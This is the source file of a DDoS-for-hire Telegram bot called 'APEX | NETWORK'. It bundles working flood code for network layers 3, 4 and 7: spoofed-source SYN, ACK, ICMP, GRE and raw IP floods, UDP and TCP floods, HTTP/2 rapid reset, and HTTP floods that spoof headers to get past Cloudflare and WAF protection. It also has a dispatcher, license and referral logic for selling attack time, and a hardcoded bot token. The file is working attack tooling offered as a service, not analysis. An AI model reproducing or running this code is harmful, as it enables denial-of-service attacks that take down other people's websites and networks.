'use strict';

/**
 * APEX | NETWORK — Bot (v3, single-file)
 * ─────────────────────────────────────────────────────────────
 * Everything in one file:
 *   • Attack engine (L3 / L4 / L7) — spawned as child process of THIS file
 *   • Only external file: data/proxies.txt
 *   • Permanent force-join @L7APEXNETWORK
 *   • Developer: @L7APEX
 *   • Serial queue (1 active, 10s gap)
 *   • License system + admin panel + referral + blacklist
 *
 * Attack invocation (internal):
 *   node bot.js --attack <method> <target> <port> <duration> <threads> <proxyFile>
 * ─────────────────────────────────────────────────────────────
 */

const fs      = require('fs');
const os      = require('os');
const path    = require('path');
const crypto  = require('crypto');
const net     = require('net');
const dgram   = require('dgram');
const http    = require('http');
const https   = require('https');
const http2   = require('http2');
const tls     = require('tls');
const { spawn } = require('child_process');

let Raw = null;
try { Raw = require('raw-socket'); } catch {}

let HttpsProxyAgent = null;
try { HttpsProxyAgent = require('https-proxy-agent'); } catch {}

// ═════════════════════════════════════════════════════════════
//  METHOD REGISTRY (shared between bot UI and attacker)
// ═════════════════════════════════════════════════════════════
const METHODS = {
    // ───── L7 ─────
    browser:    { layer: 'L7', label: 'Browser Botnet',   desc: 'Realistic browser flood' },
    tls:        { layer: 'L7', label: 'TLS Handshake',    desc: 'TLS handshake flood' },
    raw:        { layer: 'L7', label: 'Raw HTTP',         desc: 'Raw socket HTTP flood' },
    http:       { layer: 'L7', label: 'HTTP/1.1',         desc: 'Keep-alive HTTP flood' },
    http2:      { layer: 'L7', label: 'HTTP/2',           desc: 'HTTP/2 stream flood' },
    https:      { layer: 'L7', label: 'HTTPS',            desc: 'HTTPS mixed flood' },
    h2:         { layer: 'L7', label: 'HTTP/2 Rapid',     desc: 'HTTP/2 rapid reset' },
    h3:         { layer: 'L7', label: 'HTTP/3 QUIC',      desc: 'QUIC/UDP flood' },
    bypass:     { layer: 'L7', label: 'WAF Bypass',       desc: 'Spoofed header bypass' },
    cloudflare: { layer: 'L7', label: 'Cloudflare',       desc: 'Cloudflare bypass flood' },
    flood:      { layer: 'L7', label: 'Flood Mixed',      desc: 'Multi-engine L7 flood' },
    rapid:      { layer: 'L7', label: 'Rapid Reset',      desc: 'HTTP/2 rapid reset flood' },
    storm:      { layer: 'L7', label: 'Storm',            desc: 'All engines storm' },
    // ───── L4 ─────
    tcp:        { layer: 'L4', label: 'TCP Flood',        desc: 'TCP connection flood' },
    udp:        { layer: 'L4', label: 'UDP Flood',        desc: 'UDP packet flood' },
    syn:        { layer: 'L4', label: 'SYN Flood',        desc: 'TCP SYN flood' },
    ack:        { layer: 'L4', label: 'ACK Flood',        desc: 'TCP ACK flood' },
    socket:     { layer: 'L4', label: 'Socket Flood',     desc: 'Raw socket flood' },
    connect:    { layer: 'L4', label: 'Connect Flood',    desc: 'Connection churn' },
    // ───── L3 ─────
    icmp:       { layer: 'L3', label: 'ICMP Flood',       desc: 'ICMP echo flood' },
    gre:        { layer: 'L3', label: 'GRE Flood',        desc: 'GRE tunnel flood' },
    ip:         { layer: 'L3', label: 'IP Flood',         desc: 'Raw IP flood' },
    ipv4:       { layer: 'L3', label: 'IPv4 Flood',       desc: 'Raw IPv4 flood' },
    ipv6:       { layer: 'L3', label: 'IPv6 Flood',       desc: 'Raw IPv6 flood' },
};

const METHODS_BY_LAYER = {
    L7: Object.keys(METHODS).filter(k => METHODS[k].layer === 'L7'),
    L4: Object.keys(METHODS).filter(k => METHODS[k].layer === 'L4'),
    L3: Object.keys(METHODS).filter(k => METHODS[k].layer === 'L3'),
};

// ═════════════════════════════════════════════════════════════
//  ATTACK ENGINE (in-process, invoked via --attack flag)
// ═════════════════════════════════════════════════════════════
const _UA_POOL = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
];
const _randUA = () => _UA_POOL[Math.floor(Math.random() * _UA_POOL.length)];
const _randIP = () => `${1 + Math.floor(Math.random() * 254)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${1 + Math.floor(Math.random() * 254)}`;

function _loadProxies(file) {
    if (!file) return [];
    try {
        const raw = fs.readFileSync(file, 'utf8');
        return raw.split(/\r?\n/).map(l => l.trim()).filter(Boolean).map(l => {
            const m = l.match(/^([^:\s]+):(\d+)$/);
            return m ? { host: m[1], port: parseInt(m[2]) } : null;
        }).filter(Boolean);
    } catch { return []; }
}

function _checksum(buf) {
    let sum = 0;
    for (let i = 0; i < buf.length - 1; i += 2) sum += (buf[i] << 8) + buf[i + 1];
    if (buf.length % 2) sum += buf[buf.length - 1] << 8;
    while (sum > 0xffff) sum = (sum & 0xffff) + (sum >>> 16);
    return (~sum) & 0xffff;
}

function _ipToInt(ip) {
    const p = ip.split('.').map(Number);
    return ((p[0] << 24) | (p[1] << 16) | (p[2] << 8) | p[3]) >>> 0;
}

function _ipv6ToBytes(ip) {
    let addr = ip;
    if (addr.includes('::')) {
        const [left, right] = addr.split('::');
        const lp = left ? left.split(':') : [];
        const rp = right ? right.split(':') : [];
        const need = 8 - lp.length - rp.length;
        addr = [...lp, ...Array(need).fill('0'), ...rp].join(':');
    }
    const parts = addr.split(':').map(p => parseInt(p, 16) || 0);
    const buf = Buffer.alloc(16);
    for (let i = 0; i < 8; i++) buf.writeUInt16BE(parts[i] || 0, i * 2);
    return buf;
}

function _randomIPv6() {
    const buf = Buffer.alloc(16);
    for (let i = 0; i < 16; i++) buf[i] = Math.floor(Math.random() * 256);
    return buf;
}

// ─── concurrency loop helper ───
function _loop(endAt, concurrency, makeWorker) {
    return new Promise(resolve => {
        let active = 0;
        const one = () => {
            if (Date.now() >= endAt || active >= concurrency) return;
            active++;
            let done = false;
            const finish = () => {
                if (done) return;
                done = true;
                active--;
                setImmediate(one);
            };
            try { makeWorker(finish, endAt); } catch { finish(); }
        };
        for (let i = 0; i < concurrency; i++) one();
        const tick = setInterval(() => {
            if (Date.now() >= endAt && active === 0) { clearInterval(tick); resolve(); }
        }, 200);
    });
}

// ─── PACKET BUILDERS ───
function _buildTCP(srcIP, dstIP, srcPort, dstPort, flags) {
    const ip = Buffer.alloc(20);
    ip[0] = 0x45;
    ip.writeUInt16BE(40, 2);
    ip.writeUInt16BE(Math.floor(Math.random() * 65535), 4);
    ip.writeUInt16BE(0x4000, 6);
    ip[8] = 64;
    ip[9] = 6;
    ip.writeUInt32BE(_ipToInt(srcIP) >>> 0, 12);
    ip.writeUInt32BE(_ipToInt(dstIP) >>> 0, 16);
    ip.writeUInt16BE(0, 10);
    ip.writeUInt16BE(_checksum(ip), 10);

    const tcp = Buffer.alloc(20);
    tcp.writeUInt16BE(srcPort, 0);
    tcp.writeUInt16BE(dstPort, 2);
    tcp.writeUInt32BE(Math.floor(Math.random() * 0xffffffff) >>> 0, 4);
    tcp.writeUInt32BE(0, 8);
    tcp[12] = 0x50;
    tcp[13] = flags;
    tcp.writeUInt16BE(64240, 14);

    const pseudo = Buffer.alloc(12);
    pseudo.writeUInt32BE(_ipToInt(srcIP) >>> 0, 0);
    pseudo.writeUInt32BE(_ipToInt(dstIP) >>> 0, 4);
    pseudo[8] = 0; pseudo[9] = 6;
    pseudo.writeUInt16BE(20, 10);
    tcp.writeUInt16BE(_checksum(Buffer.concat([pseudo, tcp])), 16);

    return Buffer.concat([ip, tcp]);
}

function _buildICMP(dstIP, seq) {
    const payloadLen = 56;
    const ip = Buffer.alloc(20);
    ip[0] = 0x45;
    ip.writeUInt16BE(20 + 8 + payloadLen, 2);
    ip.writeUInt16BE(seq & 0xffff, 4);
    ip.writeUInt16BE(0x4000, 6);
    ip[8] = 64;
    ip[9] = 1;
    ip.writeUInt32BE(_ipToInt(_randIP()) >>> 0, 12);
    ip.writeUInt32BE(_ipToInt(dstIP) >>> 0, 16);
    ip.writeUInt16BE(_checksum(ip), 10);

    const icmp = Buffer.alloc(8 + payloadLen);
    icmp[0] = 8;
    icmp[1] = 0;
    icmp.writeUInt16BE(Math.floor(Math.random() * 65535), 4);
    icmp.writeUInt16BE(seq & 0xffff, 6);
    for (let i = 8; i < icmp.length; i++) icmp[i] = Math.floor(Math.random() * 256);
    icmp.writeUInt16BE(_checksum(icmp), 2);

    return Buffer.concat([ip, icmp]);
}

function _buildGRE(dstIP) {
    const payloadLen = 64;
    const ip = Buffer.alloc(20);
    ip[0] = 0x45;
    ip.writeUInt16BE(20 + 4 + payloadLen, 2);
    ip.writeUInt16BE(Math.floor(Math.random() * 65535), 4);
    ip.writeUInt16BE(0x4000, 6);
    ip[8] = 64;
    ip[9] = 47;
    ip.writeUInt32BE(_ipToInt(_randIP()) >>> 0, 12);
    ip.writeUInt32BE(_ipToInt(dstIP) >>> 0, 16);
    ip.writeUInt16BE(_checksum(ip), 10);

    const gre = Buffer.alloc(4 + payloadLen);
    gre.writeUInt16BE(0x0800, 2);
    for (let i = 4; i < gre.length; i++) gre[i] = Math.floor(Math.random() * 256);

    return Buffer.concat([ip, gre]);
}

function _buildRawIP(dstIP, protocol) {
    const payloadLen = 64;
    const ip = Buffer.alloc(20);
    ip[0] = 0x45;
    ip.writeUInt16BE(20 + payloadLen, 2);
    ip.writeUInt16BE(Math.floor(Math.random() * 65535), 4);
    ip.writeUInt16BE(0x4000, 6);
    ip[8] = 64;
    ip[9] = protocol;
    ip.writeUInt32BE(_ipToInt(_randIP()) >>> 0, 12);
    ip.writeUInt32BE(_ipToInt(dstIP) >>> 0, 16);
    ip.writeUInt16BE(_checksum(ip), 10);

    const payload = Buffer.alloc(payloadLen);
    for (let i = 0; i < payloadLen; i++) payload[i] = Math.floor(Math.random() * 256);

    return Buffer.concat([ip, payload]);
}

function _buildIPv6(dstIPv6) {
    const payloadLen = 64;
    const hdr = Buffer.alloc(40 + payloadLen);
    hdr.writeUInt32BE(0x60000000, 0);
    hdr.writeUInt16BE(payloadLen, 4);
    hdr[6] = 17;
    hdr[7] = 64;
    _randomIPv6().copy(hdr, 8);
    _ipv6ToBytes(dstIPv6).copy(hdr, 24);
    for (let i = 40; i < hdr.length; i++) hdr[i] = Math.floor(Math.random() * 256);
    return hdr;
}

// ─── L7 WORKERS ───
function _httpWorker({ host, port, path: p, scheme, endAt, threads, proxies }) {
    return _loop(endAt, threads, (finish, end) => {
        const proto = scheme === 'https' ? https : http;
        const agent = (proxies && proxies.length && HttpsProxyAgent)
            ? (() => { const px = proxies[Math.floor(Math.random() * proxies.length)]; try { return new HttpsProxyAgent(`http://${px.host}:${px.port}`); } catch { return null; } })()
            : new proto.Agent({ keepAlive: true, maxSockets: 8 });
        const fire = () => {
            if (Date.now() >= end) { try { agent?.destroy?.(); } catch {} return finish(); }
            for (let i = 0; i < 8; i++) {
                const opts = {
                    host, port, path: p, method: 'GET', agent,
                    headers: {
                        'User-Agent': _randUA(),
                        'Accept': '*/*',
                        'Accept-Language': 'en-US,en;q=0.9',
                        'Accept-Encoding': 'gzip, deflate, br',
                        'Connection': 'keep-alive',
                        'Cache-Control': 'no-cache',
                    },
                };
                const req = proto.request(opts, res => res.resume());
                req.on('error', () => {});
                req.end();
            }
            setImmediate(fire);
        };
        fire();
    });
}

function _rawHTTPWorker({ host, port, path: p, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect(port, host);
        let iv = null;
        const fin = () => { if (iv) clearInterval(iv); try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.on('connect', () => {
            const req = `GET ${p} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${_randUA()}\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n`;
            iv = setInterval(() => {
                if (Date.now() >= end) return fin();
                try { sock.write(req); } catch { fin(); }
            }, 2);
        });
        sock.setTimeout(8000, fin);
    });
}

function _tlsWorker({ host, port, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = tls.connect({ host, port, rejectUnauthorized: false, servername: host });
        let done = false;
        const fin = () => { if (done) return; done = true; try { sock.destroy(); } catch {} finish(); };
        sock.on('secureConnect', fin);
        sock.on('error', fin);
        sock.on('close', fin);
        sock.setTimeout(3000, fin);
    });
}

function _http2Worker({ host, port, path: p, scheme, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        let client;
        try { client = http2.connect(`${scheme}://${host}:${port}`); } catch { return finish(); }
        client.on('error', finish);
        client.on('close', finish);
        const fire = () => {
            if (Date.now() >= end) { try { client.close(); } catch {} return finish(); }
            for (let i = 0; i < 16; i++) {
                try {
                    const req = client.request({ ':path': p, ':method': 'GET', 'user-agent': _randUA() });
                    req.on('response', () => {});
                    req.on('error', () => {});
                    req.end();
                } catch {}
            }
            setImmediate(fire);
        };
        fire();
    });
}

function _h2RapidWorker({ host, port, path: p, scheme, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        let client;
        try { client = http2.connect(`${scheme}://${host}:${port}`); } catch { return finish(); }
        client.on('error', finish);
        const fire = () => {
            if (Date.now() >= end) { try { client.close(); } catch {} return finish(); }
            for (let i = 0; i < 32; i++) {
                try {
                    const req = client.request({ ':path': p, ':method': 'GET' });
                    req.on('error', () => {});
                    req.close(http2.constants.NGHTTP2_CANCEL);
                } catch {}
            }
            setImmediate(fire);
        };
        fire();
    });
}

function _bypassWorker({ host, port, path: p, scheme, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const proto = scheme === 'https' ? https : http;
        const agent = new proto.Agent({ keepAlive: true, maxSockets: 8 });
        const fire = () => {
            if (Date.now() >= end) { try { agent.destroy(); } catch {} return finish(); }
            for (let i = 0; i < 8; i++) {
                const headers = {
                    'User-Agent': _randUA(),
                    'X-Forwarded-For': _randIP(),
                    'X-Real-IP': _randIP(),
                    'X-Originating-IP': _randIP(),
                    'X-Remote-IP': _randIP(),
                    'X-Remote-Addr': _randIP(),
                    'X-Client-IP': _randIP(),
                    'CF-Connecting-IP': _randIP(),
                    'True-Client-IP': _randIP(),
                    'X-Forwarded-Host': host,
                    'X-Forwarded-Proto': 'https',
                    'Accept': '*/*',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache',
                };
                const req = proto.request({ host, port, path: p, method: 'GET', agent, headers }, res => res.resume());
                req.on('error', () => {});
                req.end();
            }
            setImmediate(fire);
        };
        fire();
    });
}

function _cloudflareWorker({ host, port, path: p, scheme, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const proto = scheme === 'https' ? https : http;
        const agent = new proto.Agent({ keepAlive: true, maxSockets: 16 });
        const fire = () => {
            if (Date.now() >= end) { try { agent.destroy(); } catch {} return finish(); }
            for (let i = 0; i < 16; i++) {
                const headers = {
                    'User-Agent': _randUA(),
                    'CF-Connecting-IP': _randIP(),
                    'CF-IPCountry': 'US',
                    'CF-RAY': Math.random().toString(36).substring(2, 18),
                    'CF-Visitor': '{"scheme":"https"}',
                    'X-Forwarded-For': _randIP(),
                    'X-Real-IP': _randIP(),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Cache-Control': 'no-store, no-cache, must-revalidate',
                    'Pragma': 'no-cache',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                };
                const req = proto.request({ host, port, path: p, method: 'GET', agent, headers }, res => res.resume());
                req.on('error', () => {});
                req.end();
            }
            setImmediate(fire);
        };
        fire();
    });
}

function _browserWorker({ host, port, path: p, scheme, endAt, threads, proxies }) {
    return _loop(endAt, threads, (finish, end) => {
        const proto = scheme === 'https' ? https : http;
        const agent = new proto.Agent({ keepAlive: true, maxSockets: 8 });
        const fire = () => {
            if (Date.now() >= end) { try { agent.destroy(); } catch {} return finish(); }
            for (let i = 0; i < 8; i++) {
                const headers = {
                    'User-Agent': _randUA(),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-User': '?1',
                    'Sec-Ch-Ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
                    'Sec-Ch-Ua-Mobile': '?0',
                    'Sec-Ch-Ua-Platform': '"Windows"',
                    'Upgrade-Insecure-Requests': '1',
                    'Connection': 'keep-alive',
                };
                const req = proto.request({ host, port, path: p, method: 'GET', agent, headers }, res => res.resume());
                req.on('error', () => {});
                req.end();
            }
            setImmediate(fire);
        };
        fire();
    });
}

async function _l7Flood(ctx) {
    const per = Math.max(1, Math.floor(ctx.threads / 4));
    await Promise.all([
        _httpWorker({ ...ctx, threads: per }),
        _rawHTTPWorker({ ...ctx, threads: per }),
        _tlsWorker({ ...ctx, threads: per }),
        _http2Worker({ ...ctx, threads: per }),
    ]);
}

async function _l7Storm(ctx) {
    const per = Math.max(1, Math.floor(ctx.threads / 5));
    await Promise.all([
        _httpWorker({ ...ctx, threads: per }),
        _rawHTTPWorker({ ...ctx, threads: per }),
        _tlsWorker({ ...ctx, threads: per }),
        _http2Worker({ ...ctx, threads: per }),
        _bypassWorker({ ...ctx, threads: per }),
    ]);
}

// ─── L4 WORKERS ───
function _tcpWorker({ host, port, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect(port, host);
        let iv = null;
        const fin = () => { if (iv) clearInterval(iv); try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.on('connect', () => {
            const buf = Buffer.alloc(1024, 'A');
            iv = setInterval(() => {
                if (Date.now() >= end) return fin();
                try { sock.write(buf); } catch { fin(); }
            }, 2);
        });
        sock.setTimeout(8000, fin);
    });
}

function _udpWorker({ host, port, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = dgram.createSocket('udp4');
        const buf = Buffer.alloc(1400, 'A');
        let done = false;
        sock.on('error', () => {});
        const iv = setInterval(() => {
            if (Date.now() >= end) {
                clearInterval(iv);
                if (!done) { done = true; try { sock.close(); } catch {} finish(); }
                return;
            }
            for (let i = 0; i < 16; i++) {
                try { sock.send(buf, 0, buf.length, port, host, () => {}); } catch {}
            }
        }, 2);
    });
}

function _synWorker({ host, port, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            const sock = Raw.createSocket({ protocol: Raw.protocol.TCP, type: Raw.SocketLevel.IPPROTO_IP });
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildTCP(_randIP(), host, Math.floor(Math.random() * 65535), port, 0x02);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect(port, host);
        let done = false;
        const fin = () => { if (done) return; done = true; try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.setTimeout(1500, fin);
    });
}

function _ackWorker({ host, port, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            const sock = Raw.createSocket({ protocol: Raw.protocol.TCP, type: Raw.SocketLevel.IPPROTO_IP });
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildTCP(_randIP(), host, Math.floor(Math.random() * 65535), port, 0x10);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect(port, host);
        let done = false;
        const fin = () => { if (done) return; done = true; try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.setTimeout(1500, fin);
    });
}

function _socketWorker({ host, port, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect({ host, port });
        let done = false;
        const fin = () => { if (done) return; done = true; try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.setTimeout(2000, fin);
    });
}

function _connectWorker({ host, port, endAt, threads }) {
    return _loop(endAt, threads, (finish, end) => {
        const sock = net.connect(port, host);
        let done = false;
        const fin = () => { if (done) return; done = true; try { sock.destroy(); } catch {} finish(); };
        sock.on('error', fin);
        sock.on('close', fin);
        sock.on('connect', () => setTimeout(fin, 50));
        sock.setTimeout(3000, fin);
    });
}

// ─── L3 WORKERS ───
function _icmpWorker({ host, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            const sock = Raw.createSocket({ protocol: Raw.protocol.ICMP, type: Raw.SocketLevel.IPPROTO_IP });
            sock.on('error', () => {});
            let seq = 0;
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildICMP(host, seq++);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    // fallback — UDP flood to port 1
    return _loop(endAt, threads, (finish, end) => {
        const sock = dgram.createSocket('udp4');
        const buf = Buffer.alloc(1024, 'X');
        let done = false;
        sock.on('error', () => {});
        const iv = setInterval(() => {
            if (Date.now() >= end) { clearInterval(iv); if (!done) { done = true; try { sock.close(); } catch {} finish(); } return; }
            for (let i = 0; i < 8; i++) { try { sock.send(buf, 0, buf.length, 1, host, () => {}); } catch {} }
        }, 3);
    });
}

function _greWorker({ host, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            let sock;
            try { sock = Raw.createSocket({ protocol: 47, type: Raw.SocketLevel.IPPROTO_IP }); } catch { return finish(); }
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildGRE(host);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _icmpWorker({ host, endAt, threads });
}

function _ipWorker({ host, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            const sock = Raw.createSocket({ protocol: 255, type: Raw.SocketLevel.IPPROTO_IP });
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildRawIP(host, Math.floor(Math.random() * 254) + 1);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _icmpWorker({ host, endAt, threads });
}

function _ipv4Worker({ host, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            const sock = Raw.createSocket({ protocol: 255, type: Raw.SocketLevel.IPPROTO_IP });
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildRawIP(host, 6);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _icmpWorker({ host, endAt, threads });
}

function _ipv6Worker({ host, endAt, threads }) {
    if (Raw) {
        return _loop(endAt, threads, (finish, end) => {
            let sock;
            try { sock = Raw.createSocket({ protocol: 41, type: Raw.SocketLevel.IPPROTO_IPV6 }); } catch { return finish(); }
            sock.on('error', () => {});
            const fire = () => {
                if (Date.now() >= end) { try { sock.close(); } catch {} return finish(); }
                try {
                    const pkt = _buildIPv6(host);
                    Raw.write(pkt, 0, pkt.length, host, () => {});
                } catch {}
                setImmediate(fire);
            };
            fire();
        });
    }
    return _loop(endAt, threads, (finish, end) => {
        const sock = dgram.createSocket('udp6');
        const buf = Buffer.alloc(1024, 'Y');
        let done = false;
        sock.on('error', () => {});
        const iv = setInterval(() => {
            if (Date.now() >= end) { clearInterval(iv); if (!done) { done = true; try { sock.close(); } catch {} finish(); } return; }
            for (let i = 0; i < 8; i++) { try { sock.send(buf, 0, buf.length, 1, host, () => {}); } catch {} }
        }, 3);
    });
}

// ─── DISPATCHER ───
const _RUNNERS = {
    browser:    c => _browserWorker(c),
    tls:        c => _tlsWorker(c),
    raw:        c => _rawHTTPWorker(c),
    http:       c => _httpWorker(c),
    http2:      c => _http2Worker(c),
    https:      c => _httpWorker({ ...c, scheme: 'https' }),
    h2:         c => _http2Worker(c),
    h3:         c => _udpWorker({ host: c.host, port: c.port || 443, endAt: c.endAt, threads: c.threads }),
    bypass:     c => _bypassWorker(c),
    cloudflare: c => _cloudflareWorker(c),
    flood:      c => _l7Flood(c),
    rapid:      c => _h2RapidWorker(c),
    storm:      c => _l7Storm(c),
    tcp:        c => _tcpWorker(c),
    udp:        c => _udpWorker(c),
    syn:        c => _synWorker(c),
    ack:        c => _ackWorker(c),
    socket:     c => _socketWorker(c),
    connect:    c => _connectWorker(c),
    icmp:       c => _icmpWorker(c),
    gre:        c => _greWorker(c),
    ip:         c => _ipWorker(c),
    ipv4:       c => _ipv4Worker(c),
    ipv6:       c => _ipv6Worker(c),
};

async function runAttackProcess(args) {
    const [method, target, portStr, durStr, thrStr, proxyFile] = args;
    if (!method || !target) throw new Error('missing args');
    const M = METHODS[method];
    if (!M) throw new Error('unknown method: ' + method);

    const duration = parseInt(durStr) || 60;
    const threads  = Math.min(parseInt(thrStr) || 20, 500);
    const endAt    = Date.now() + duration * 1000;
    const proxies  = _loadProxies(proxyFile || '');

    let host = target, port = parseInt(portStr) || 80, pathUrl = '/', scheme = 'http';
    if (M.layer === 'L7') {
        let t = target;
        if (!/^https?:\/\//i.test(t)) t = 'http://' + t;
        const u = new URL(t);
        host    = u.hostname;
        pathUrl = u.pathname + u.search || '/';
        scheme  = u.protocol.replace(':', '');
        port    = parseInt(u.port) || (scheme === 'https' ? 443 : 80);
    }

    const ctx = { method, host, port, path: pathUrl, scheme, duration, threads, endAt, proxies };
    const runner = _RUNNERS[method];
    if (!runner) throw new Error('no runner for ' + method);

    console.log(`[APEX] ${M.layer} · ${method} → ${host}${port ? ':' + port : ''} | ${duration}s | ${threads}t | ${proxies.length} proxies`);
    await runner(ctx);
    console.log(`[APEX] ${method} done`);
}

// ═════════════════════════════════════════════════════════════
//  ATTACK MODE CHECK — bail before bot init
// ═════════════════════════════════════════════════════════════
if (process.argv[2] === '--attack') {
    runAttackProcess(process.argv.slice(3))
        .then(() => process.exit(0))
        .catch(e => { console.error('[APEX] attack error:', e.message); process.exit(1); });
} else {
    startBot();
}

// ═════════════════════════════════════════════════════════════
//  BOT CODE
// ═════════════════════════════════════════════════════════════
function startBot() {

const TelegramBot = require('node-telegram-bot-api');
const Bot = typeof TelegramBot === 'function'
    ? TelegramBot
    : (TelegramBot && (TelegramBot.default || TelegramBot.TelegramBot)) || null;
if (typeof Bot !== 'function') throw new Error('node-telegram-bot-api did not export a constructor.');

const CONFIG = {
    OWNER_ID:   8872751291,
    BOT_TOKEN:  '9030160105:AAFRI9E76I6QRx9n14y6VCgm7jgrzhqA94Q',

    BOT_NAME:   'APEX | NETWORK',
    DEV_TAG:    '@L7APEX',
    DEV_URL:    'https://t.me/L7APEX',

    MAX_ATTACK_DURATION: 86400,
    HARD_MAX_THREADS:    100,
    HARD_MAX_RATE:       100000,

    DEFAULT_MAX_ATTACK_DURATION: 120,
    DEFAULT_MAX_THREADS:         20,
    DEFAULT_MAX_RATE:            64,

    MAX_CONCURRENT_ATTACKS: 1,
    MAX_QUEUE_SIZE:         200,
    MIN_FREE_MEM_MB:        256,
    QUEUE_GAP_MS:           10000,

    REFERRAL_TARGET: 3,

    DATA_DIR: path.join(__dirname, 'data'),
    TMP_DIR:  path.join(__dirname, 'data', 'tmp'),
};

const FORCE_JOIN = [{
    username:   'L7APEXNETWORK',
    title:      'APEX | NETWORK',
    inviteLink: 'https://t.me/L7APEXNETWORK',
}];

const REFERRAL_REWARD = {
    durationDays:      1,
    maxUses:           1,
    dailyLimit:        20,
    cooldownSeconds:   50,
    maxConcurrent:     1,
    maxAttackDuration: 120,
    maxThreads:        50,
    maxRate:           64,
};

if (!fs.existsSync(CONFIG.DATA_DIR)) fs.mkdirSync(CONFIG.DATA_DIR, { recursive: true });
if (!fs.existsSync(CONFIG.TMP_DIR))  fs.mkdirSync(CONFIG.TMP_DIR,  { recursive: true });

const FILES = {
    users:     path.join(CONFIG.DATA_DIR, 'users.json'),
    licenses:  path.join(CONFIG.DATA_DIR, 'licenses.json'),
    admins:    path.join(CONFIG.DATA_DIR, 'admins.json'),
    stats:     path.join(CONFIG.DATA_DIR, 'stats.json'),
    proxies:   path.join(CONFIG.DATA_DIR, 'proxies.txt'),
    referrals: path.join(CONFIG.DATA_DIR, 'referrals.json'),
    blacklist: path.join(CONFIG.DATA_DIR, 'blacklist.json'),
};

